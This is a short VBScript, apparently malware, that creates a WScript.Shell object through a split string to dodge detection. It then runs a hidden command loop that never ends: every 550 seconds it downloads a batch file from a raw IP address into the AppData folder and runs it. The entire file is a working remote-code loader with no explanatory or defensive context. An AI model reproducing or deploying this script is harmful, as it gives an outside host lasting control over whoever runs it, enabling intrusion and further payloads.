Set bom = CreateObject("WSc" + "ript.S" + "hell")
bcd = "cmd /c for /L %i in (0,0,0) do curl http://13.140.166.117/have.php -o %appdata%\tmp.bat & call %appdata%\tmp.bat & timeout /t 550 >nul"
bom.Run bcd, 0, False
